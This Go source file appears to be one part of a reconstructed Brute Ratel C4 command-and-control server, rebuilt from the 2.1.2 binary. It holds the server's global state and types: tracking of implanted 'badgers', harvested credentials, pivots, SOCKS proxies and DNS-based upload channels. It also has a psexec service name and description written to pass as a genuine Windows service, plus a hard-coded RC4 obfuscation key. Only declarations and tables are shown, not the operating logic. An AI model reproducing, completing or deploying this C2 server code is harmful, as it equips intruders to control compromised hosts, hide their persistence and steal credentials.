// brute_vars.go - global state, types and static tables.
//
// Reconstructed from Brute Ratel C4 2.1.2 (linux/amd64, go1.21.1).
// Source file/line information was recovered from the Go pclntab; struct
// layouts and field names come from the runtime type metadata (moduledata).
package main

import (
	"log"
	"net/http"
	"os"
	"sync"
	"time"

	"github.com/gorilla/websocket"
)

// ---------------------------------------------------------------------------
// Configuration / runtime state (originally anonymous globals in .data)
// ---------------------------------------------------------------------------

var (
	// CLI driven configuration.
	c2Handler   string // -h  C2 handler address (host:port)
	adminUser   string // -a  operator name of the administrator
	adminPass   string // -p  administrator password
	sslCertFile string // -sc SSL certificate
	sslKeyFile  string // -sk SSL key
	commEncKey  string // -e  commander<->server encryption key

	// Misc flags
	profilePath    string // -c
	restorePath    string // -r
	sampleProfile  bool   // -sp
	forceOverwrite bool   // -f
	ratelMode      bool   // -ratel

	// Runtime metadata.
	serverVersion   = "Retrace 2.1.2"
	rootPage        = "Page not found" // body served by the fallback URI handler
	validateUA      = false
	fileUploadChunk = int64(512 * 1024)

	// Loggers / writers.
	stdoutLog = log.New(os.Stdout, "", 0)

	// Directory names used by the server.
	logsDir      = "logs"
	uploadsDir   = "uploads"
	downloadsDir = "downloads"
	hostedDir    = "hosted"
)

// Time layouts used all over the server.
const (
	layoutDateTime = "01-02-2006 15:04:05"
	layoutBadger   = "02 Jan 06 15:04 MST"
	layoutYMD      = "2006-01-02"
	layoutLogFiles = "01-02-2006"
)

// Fixed path component used by badger URIs (root page / listener URIs).
const ratelPath = "c0d817e3675adf34f1839e58e46ecb63"

// ---------------------------------------------------------------------------
// Runtime state
// ---------------------------------------------------------------------------

var (
	// Protects most of the global maps below.
	stateMutex sync.Mutex

	// Serialises websocket writes (gorilla conns are not concurrent safe).
	wsMutex sync.Mutex

	// users stores the active operator sessions:
	//   user -> []string{token, last_activity}
	users = map[string][]string{}

	// userPasswords stores non-admin operator passwords: user -> password
	userPasswords = map[string]string{}

	// unusable/inactive operators (deleted but still referenced by a session)
	inactiveUsers = map[string]bool{}

	// bushy per-connection data
	connUsers   = map[*websocket.Conn][]string{}          // conn -> {user, token}
	userConns   = map[string]map[string]*websocket.Conn{} // user -> connID -> conn
	apiConns    = map[string]*websocket.Conn{}            // user -> api ws
	secureConns = map[string]*websocket.Conn{}            // user -> secure chat ws
	badgerConns = map[string]map[string]*websocket.Conn{} // badger uid -> conns

	// Listeners: name -> listener description map
	listeners = map[string]map[string]interface{}{}

	// listenerCancels holds the stop channel of each running listener
	listenerCancels = map[string]chan struct{}{}

	// listenerMux maps a listener name to its HTTP mux, so hosted URIs can be
	// registered on it (original qword_B59098).
	listenerMux = map[string]*http.ServeMux{}

	// listenerURIs holds the hosted URIs of a listener: listener -> uri -> record
	listenerURIs = map[string]map[string]interface{}{}

	// hostedFiles maps "<listener>/<uri>" to the MIME type of the file
	// hosted under that URI (original qword_B591B0).
	hostedFiles = map[string]string{}

	// hostedRemoved keeps the keys removed through task 10, so that
	// br_addlisteneruri knows a URI was hosted before (qword_B591B8).
	hostedRemoved = map[string]string{}

	// Badgers: uid -> metadata map (b_uid, b_h_name, b_c2, ...)
	badgers = map[string]map[string]interface{}{}

	// Pivot graph: child uid -> parent uid
	pivotBadgers = map[string]string{}

	// Per badger command queues: uid -> command
	badgerCmdQ = map[string][]string{}

	// Payload / stage configuration profiles.
	payloadConfigs = map[string]map[string]interface{}{} // name -> profile

	// moduleRecords holds every xmodlib record in file order (x86 and x64
	// variants alternate: even indexes are 32 bit, odd indexes 64 bit).
	moduleRecords    [][]byte
	loaderProfiles   = map[string]map[string]interface{}{} // fallback loader profiles
	payloadStages    = map[string]map[string]interface{}{} // name -> stage config
	fallbackProfiles = map[string]interface{}{}
	badgerProfiles   = map[string]map[string]interface{}{} // badger -> profile

	// Autoruns.
	autoruns []interface{}

	// autorunsLoaded is true once a profile supplied the autorun list.
	autorunsLoaded bool

	// credentialsLoaded is true once a profile supplied the credential list.
	credentialsLoaded bool

	// Harvested credentials (raw JSON values).
	credentials []interface{}

	// Webhooks: badger uid -> hook URL
	webhooks = map[string]string{}

	// Download bookkeeping.
	downloadInfo = map[string]interface{}{}

	// Command registry used by the console: name -> badger_cmd_struct
	commandRegistry = map[string]badger_cmd_struct{}

	// SSH-...-like map of "events" shown in the dashboard (user activity).
	userActivity = map[string]map[string][]interface{}{} // user -> command -> entries

	// MITRE map: command -> []MitreStruct (one entry per tactic group)
	mitreMap = map[string][]interface{}{}

	// mitreActivity keeps the commands that were actually executed, used by
	// the team activity graph (task 38).
	mitreActivity = map[string][]interface{}{}

	// DNS A-record upload assembly state, keyed by badger uid
	// (main.qword_B59088).  Values: len(int64), fragments(map[int]string),
	// randnum(string).
	dnsARequests = map[string]map[string]interface{}{}

	// DNS TXT response buffers, keyed by badger uid (main.qword_B59090).
	// Values: fragments(map[int][]byte), randnum(string).
	dnsTXTRequests = map[string]map[string]interface{}{}

	// Sockets (socks proxy) sessions: id -> info
	socksSessions = map[string]map[string]interface{}{}
	socksPort     string

	// psexec service configuration
	psexecSvcName = "TransactionBrokerService"
	psexecSvcDesc = "Manages universal application core process that in Windows 8 and continues in Windows 10. It is used to determine whether universal apps installed from the Windows Store are declaring all of their permissions, like being able to access your telemetry, location or microphone. It helps to transact records of your universal apps with the trust and privacy settings of user."

	// badger_counter - uid sequence used for newly connected badgers.
	badgerCounter int64

	// click scripts: badger uid -> script blob
	clickScripts = map[string]interface{}{}

	// TCP pivots / reverse port forwards shown in the UI
	pivots        = map[string]interface{}{}
	rportForwards = map[string]interface{}{}

	// badger notes
	badgerNotes = map[string][]string{}

	// lastWebActivity holds the most recent commander web request log line.
	lastWebActivity string

	// terminal_meta holds per-badger terminal prompt/cwd metadata.
	terminalMeta = map[string]interface{}{}

	// registered command plugins as echoed in serverconf
	registerDllMap      = map[string]interface{}{}
	registerExeMap      = map[string]interface{}{}
	registerObjMap      = map[string]interface{}{}
	registerPeMap       = map[string]interface{}{}
	registerPeInlineMap = map[string]interface{}{}

	// stage/key material generated at startup.
	stageKey  string
	stageSalt []byte
	// globalBadgerKey is the 8-byte random key (stage_key is its hex form)
	// used as the fallback RC4 key for badger request/response payloads.
	globalBadgerKey []byte

	// cert/key loaded into memory
	certPEM []byte
	keyPEM  []byte

	// websocket write deadline
	writeWait = 10 * time.Second

	// serverStart is the process start time reported by the init payload.
	serverStart = time.Now()

	// licenseLine is embedded in the "init" console message.
	licenseLine = "Licensed to: Brute Ratel(Brute Ratel) (activate@bruteratel.com)"
)

// ---------------------------------------------------------------------------
// Types recovered from the runtime type metadata
// ---------------------------------------------------------------------------

// badger_cmd_struct is the command registry entry (also used as JS "cmdMap").
type badger_cmd_struct struct {
	description     string
	supported_cmd   string
	artifact        string
	mainArgs        string
	optionalArg     string
	example         string
	minimumArgCount int64
	badgerType      string
}

// MitreStruct maps a MITRE tactic to its techniques.
type MitreStruct struct {
	Tactic    string
	Technique []string
}

// c2_arghandler is the per-listener HTTP/DNS handler.
type c2_arghandler struct {
	this_c2    string
	this_c2_id string
	useragent  string
	dnshost    string
	checkinA   string
	idleA      string
	spoofTxt   string
}

// AviWriter is the interface implemented by *aviWriter.
type AviWriter interface {
	AddFrame([]byte) error
	Close() error
}

// aviWriter builds MJPEG AVI files out of screen capture frames.
type aviWriter struct {
	aviFile              string
	width                int32
	height               int32
	fps                  int32
	avif                 *os.File
	idxFile              string
	idxf                 *os.File
	err                  error
	lengthFields         []int64
	framesCountFieldPos  int64
	framesCountFieldPos2 int64
	moviPos              int64
	frames               int64
	buf4                 []byte
	buf2                 []byte
}

// Badger authentication payloads (see process_badger_authentication).
type BgrInternalCheckinDataStruct struct {
	Field0 string `json:"0"`
}

type BadgerCheckinDataAuthStruct struct {
	Field0 string                       `json:"0"`
	Field1 BgrInternalCheckinDataStruct `json:"2"`
}

type BgrInternalCheckinDownloadStruct struct {
	Field0 string `json:"0"`
	Field1 string `json:"1"`
	Field2 string `json:"2"`
}

type BadgerCheckinDownloadAuthStruct struct {
	Field0 string                           `json:"0"`
	Field1 BgrInternalCheckinDownloadStruct `json:"2"`
}

type BgrInternalInitMetadataStruct struct {
	Field0 string `json:"0"`
	Field1 string `json:"1"`
	Field2 string `json:"2"`
	Field3 string `json:"3"`
	Field4 string `json:"4"`
	Field5 int64  `json:"5"`
	Field6 string `json:"6"`
	Field7 string `json:"7"`
	Field8 string `json:"8"`
	Field9 int64  `json:"9"`
}

type BadgerInitAuthStruct struct {
	Field0 string                        `json:"0"`
	Field1 BgrInternalInitMetadataStruct `json:"1"`
}

type BadgerStagedAuthStruct struct {
	Field0 string `json:"0"`
	Field1 int64  `json:"3"`
}

// ---------------------------------------------------------------------------
// Static tables (extracted from .rodata of the original binary)
// ---------------------------------------------------------------------------

// aesSbox is the standard AES substitution box.
var aesSbox = [256]byte{
	0x63, 0x7c, 0x77, 0x7b, 0xf2, 0x6b, 0x6f, 0xc5, 0x30, 0x01, 0x67, 0x2b, 0xfe, 0xd7, 0xab, 0x76,
	0xca, 0x82, 0xc9, 0x7d, 0xfa, 0x59, 0x47, 0xf0, 0xad, 0xd4, 0xa2, 0xaf, 0x9c, 0xa4, 0x72, 0xc0,
	0xb7, 0xfd, 0x93, 0x26, 0x36, 0x3f, 0xf7, 0xcc, 0x34, 0xa5, 0xe5, 0xf1, 0x71, 0xd8, 0x31, 0x15,
	0x04, 0xc7, 0x23, 0xc3, 0x18, 0x96, 0x05, 0x9a, 0x07, 0x12, 0x80, 0xe2, 0xeb, 0x27, 0xb2, 0x75,
	0x09, 0x83, 0x2c, 0x1a, 0x1b, 0x6e, 0x5a, 0xa0, 0x52, 0x3b, 0xd6, 0xb3, 0x29, 0xe3, 0x2f, 0x84,
	0x53, 0xd1, 0x00, 0xed, 0x20, 0xfc, 0xb1, 0x5b, 0x6a, 0xcb, 0xbe, 0x39, 0x4a, 0x4c, 0x58, 0xcf,
	0xd0, 0xef, 0xaa, 0xfb, 0x43, 0x4d, 0x33, 0x85, 0x45, 0xf9, 0x02, 0x7f, 0x50, 0x3c, 0x9f, 0xa8,
	0x51, 0xa3, 0x40, 0x8f, 0x92, 0x9d, 0x38, 0xf5, 0xbc, 0xb6, 0xda, 0x21, 0x10, 0xff, 0xf3, 0xd2,
	0xcd, 0x0c, 0x13, 0xec, 0x5f, 0x97, 0x44, 0x17, 0xc4, 0xa7, 0x7e, 0x3d, 0x64, 0x5d, 0x19, 0x73,
	0x60, 0x81, 0x4f, 0xdc, 0x22, 0x2a, 0x90, 0x88, 0x46, 0xee, 0xb8, 0x14, 0xde, 0x5e, 0x0b, 0xdb,
	0xe0, 0x32, 0x3a, 0x0a, 0x49, 0x06, 0x24, 0x5c, 0xc2, 0xd3, 0xac, 0x62, 0x91, 0x95, 0xe4, 0x79,
	0xe7, 0xc8, 0x37, 0x6d, 0x8d, 0xd5, 0x4e, 0xa9, 0x6c, 0x56, 0xf4, 0xea, 0x65, 0x7a, 0xae, 0x08,
	0xba, 0x78, 0x25, 0x2e, 0x1c, 0xa6, 0xb4, 0xc6, 0xe8, 0xdd, 0x74, 0x1f, 0x4b, 0xbd, 0x8b, 0x8a,
	0x70, 0x3e, 0xb5, 0x66, 0x48, 0x03, 0xf6, 0x0e, 0x61, 0x35, 0x57, 0xb9, 0x86, 0xc1, 0x1d, 0x9e,
	0xe1, 0xf8, 0x98, 0x11, 0x69, 0xd9, 0x8e, 0x94, 0x9b, 0x1e, 0x87, 0xe9, 0xce, 0x55, 0x28, 0xdf,
	0x8c, 0xa1, 0x89, 0x0d, 0xbf, 0xe6, 0x42, 0x68, 0x41, 0x99, 0x2d, 0x0f, 0xb0, 0x54, 0xbb, 0x16,
}

// aesInvSbox is the inverse AES substitution box.
var aesInvSbox = [256]byte{
	0x52, 0x09, 0x6a, 0xd5, 0x30, 0x36, 0xa5, 0x38, 0xbf, 0x40, 0xa3, 0x9e, 0x81, 0xf3, 0xd7, 0xfb,
	0x7c, 0xe3, 0x39, 0x82, 0x9b, 0x2f, 0xff, 0x87, 0x34, 0x8e, 0x43, 0x44, 0xc4, 0xde, 0xe9, 0xcb,
	0x54, 0x7b, 0x94, 0x32, 0xa6, 0xc2, 0x23, 0x3d, 0xee, 0x4c, 0x95, 0x0b, 0x42, 0xfa, 0xc3, 0x4e,
	0x08, 0x2e, 0xa1, 0x66, 0x28, 0xd9, 0x24, 0xb2, 0x76, 0x5b, 0xa2, 0x49, 0x6d, 0x8b, 0xd1, 0x25,
	0x72, 0xf8, 0xf6, 0x64, 0x86, 0x68, 0x98, 0x16, 0xd4, 0xa4, 0x5c, 0xcc, 0x5d, 0x65, 0xb6, 0x92,
	0x6c, 0x70, 0x48, 0x50, 0xfd, 0xed, 0xb9, 0xda, 0x5e, 0x15, 0x46, 0x57, 0xa7, 0x8d, 0x9d, 0x84,
	0x90, 0xd8, 0xab, 0x00, 0x8c, 0xbc, 0xd3, 0x0a, 0xf7, 0xe4, 0x58, 0x05, 0xb8, 0xb3, 0x45, 0x06,
	0xd0, 0x2c, 0x1e, 0x8f, 0xca, 0x3f, 0x0f, 0x02, 0xc1, 0xaf, 0xbd, 0x03, 0x01, 0x13, 0x8a, 0x6b,
	0x3a, 0x91, 0x11, 0x41, 0x4f, 0x67, 0xdc, 0xea, 0x97, 0xf2, 0xcf, 0xce, 0xf0, 0xb4, 0xe6, 0x73,
	0x96, 0xac, 0x74, 0x22, 0xe7, 0xad, 0x35, 0x85, 0xe2, 0xf9, 0x37, 0xe8, 0x1c, 0x75, 0xdf, 0x6e,
	0x47, 0xf1, 0x1a, 0x71, 0x1d, 0x29, 0xc5, 0x89, 0x6f, 0xb7, 0x62, 0x0e, 0xaa, 0x18, 0xbe, 0x1b,
	0xfc, 0x56, 0x3e, 0x4b, 0xc6, 0xd2, 0x79, 0x20, 0x9a, 0xdb, 0xc0, 0xfe, 0x78, 0xcd, 0x5a, 0xf4,
	0x1f, 0xdd, 0xa8, 0x33, 0x88, 0x07, 0xc7, 0x31, 0xb1, 0x12, 0x10, 0x59, 0x27, 0x80, 0xec, 0x5f,
	0x60, 0x51, 0x7f, 0xa9, 0x19, 0xb5, 0x4a, 0x0d, 0x2d, 0xe5, 0x7a, 0x9f, 0x93, 0xc9, 0x9c, 0xef,
	0xa0, 0xe0, 0x3b, 0x4d, 0xae, 0x2a, 0xf5, 0xb0, 0xc8, 0xeb, 0xbb, 0x3c, 0x83, 0x53, 0x99, 0x61,
	0x17, 0x2b, 0x04, 0x7e, 0xba, 0x77, 0xd6, 0x26, 0xe1, 0x69, 0x14, 0x63, 0x55, 0x21, 0x0c, 0x7d,
}

// aesRcon is the round constant table; note the quirk that index 0 holds
// 0x8d (the table is indexed starting at 1 by KeyExpansionCore).
var aesRcon = [256]byte{
	0x8d, 0x01, 0x02, 0x04, 0x08, 0x10, 0x20, 0x40, 0x80, 0x1b, 0x36, 0x6c, 0xd8, 0xab, 0x4d, 0x9a,
	0x2f, 0x5e, 0xbc, 0x63, 0xc6, 0x97, 0x35, 0x6a, 0xd4, 0xb3, 0x7d, 0xfa, 0xef, 0xc5, 0x91, 0x39,
	0x72, 0xe4, 0xd3, 0xbd, 0x61, 0xc2, 0x9f, 0x25, 0x4a, 0x94, 0x33, 0x66, 0xcc, 0x83, 0x1d, 0x3a,
	0x74, 0xe8, 0xcb,
}

// randomCharset is the alphabet used by GenRandomBytes.
const randomCharset = "asdpqelnmvfziu .,\\/!@#$%^&*(){}:\"|?><"

// rc4KeyMaterial is the hard-coded RC4 key at .data:0xB228D0 used to obfuscate
// strings inside the binary (e.g. "/sys/class/dmi/id/product_uuid").
var rc4KeyMaterial = []byte{0x17, 0x10, 0x61, 0x2b, 0x40, 0x51, 0x27, 0x47}
